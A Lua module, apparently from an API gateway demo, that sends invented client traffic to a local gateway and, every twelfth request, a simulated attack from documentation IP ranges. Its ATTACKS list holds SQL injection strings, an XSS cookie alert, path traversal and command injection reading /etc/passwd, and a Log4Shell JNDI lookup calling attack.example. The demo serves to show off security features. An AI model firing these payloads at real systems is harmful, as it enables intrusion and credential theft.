--- The clients of the sample API, played for the home page while a visitor keeps it
-- open. All of them are invented, and nothing comes from the visitor: the ones who
-- attack have addresses kept for documentation, that belong to nobody.
local cjson = require "cjson.safe"
local http = require "resty.http"

local _M = {}

local GATEWAY = "http://127.0.0.1:8000"
-- Regular, so that the page Security always has something to show.
local REQUESTS_FOR_ONE_ATTACK = 12

-- First address of large networks, for their country: nobody has it.
local COUNTRIES = {
  "90.0.0.0", "90.0.0.0", "90.0.0.0", "82.64.0.0", "53.0.0.0", "53.0.0.0", "73.0.0.0", "73.0.0.0", "12.0.0.0", "25.0.0.0",
  "133.0.0.0", "151.3.0.0", "80.24.0.0", "177.0.0.0", "1.128.0.0", "41.0.0.0", "49.32.0.0", "24.48.0.0",
}
local ATTACKING_NETWORKS = { "192.0.2.", "198.51.100.", "203.0.113." }
-- They insist, until the plugin ban refuses them.
local STUBBORN_ATTACKERS = { "192.0.2.14", "198.51.100.7", "198.51.100.23", "203.0.113.66", "203.0.113.99" }
local ATTACKS = {
  "1' OR '1'='1' -- ", "1 UNION SELECT login, password FROM users", "<script>alert(document.cookie)</script>",
  "../../../../etc/passwd", "; cat /etc/passwd", "${jndi:ldap://attack.example/a}",
}
local SEARCHES = { "verne", "austen", "the", "dracula", "hugo", "time" }

local function pick(list)
  return list[math.random(#list)]
end

--- The keys of these clients open nothing but the sample API.
local function key_of(consumer)
  return "demo-" .. consumer
end

local function browse(consumer)
  local path = math.random() < 0.5 and "/books/" .. math.random(8) or "/books?search=" .. pick(SEARCHES)
  return { path = path, key = key_of(consumer), address = pick(COUNTRIES) }
end

local function order(consumer)
  local body = cjson.encode({ book = math.random(8), quantity = math.random(3) })
  return { method = "POST", path = "/orders", body = body, key = key_of(consumer), address = pick(COUNTRIES) }
end

local function ask(consumer)
  local body = cjson.encode({ model = "demo-model", messages = { { role = "user", content = "What should I read?" } } })
  return { method = "POST", path = "/models/v1/chat/completions", body = body, key = key_of(consumer), address = pick(COUNTRIES) }
end

local function attack()
  local address = math.random() < 0.5 and pick(STUBBORN_ATTACKERS) or pick(ATTACKING_NETWORKS) .. math.random(254)
  return { path = "/reviews?search=" .. ngx.escape_uri(pick(ATTACKS)), address = address }
end

--- What a client does, with its part of the traffic in percents.
local SCENARIOS = {
  { 32, function() return browse("web-shop") end },
  { 24, function() return browse("mobile-app") end },
  -- Too fast for its quota.
  { 14, function() return browse("price-comparator") end },
  { 12, function() return { path = "/reviews", address = pick(COUNTRIES) } end },
  { 7, function() return order("web-shop") end },
  { 3, function() return { path = "/books/404", key = key_of("mobile-app"), address = pick(COUNTRIES) } end },
  { 2, function() return { path = "/books", key = "stolen", address = pick(COUNTRIES) } end },
  { 3, function() return ask("alice") end },
  { 2, function() return ask("bruno") end },
  { 1, function() return ask("chloe") end },
}

local function choose()
  local draw = math.random(100)
  for _, scenario in ipairs(SCENARIOS) do
    draw = draw - scenario[1]
    if draw <= 0 then
      return scenario[2]()
    end
  end
end

local sent = 0

--- Sends one request to the gateway, and tells what happened.
function _M.play()
  sent = sent + 1
  local request = sent % REQUESTS_FOR_ONE_ATTACK == 0 and attack() or choose()
  local method = request.method or "GET"
  local client = http.new()
  client:set_timeout(10000)
  local answer = client:request_uri(GATEWAY .. request.path, {
    method = method,
    body = request.body,
    headers = {
      ["Host"] = "bookshop.example", ["User-Agent"] = "demo", ["Accept"] = "application/json",
      ["Content-Type"] = request.body and "application/json", ["X-API-Key"] = request.key,
      ["X-Forwarded-For"] = request.address,
    },
  })
  if not answer then
    return ngx.exit(502)
  end
  ngx.say(cjson.encode({ method = method, path = request.path, status = answer.status }))
end

return _M
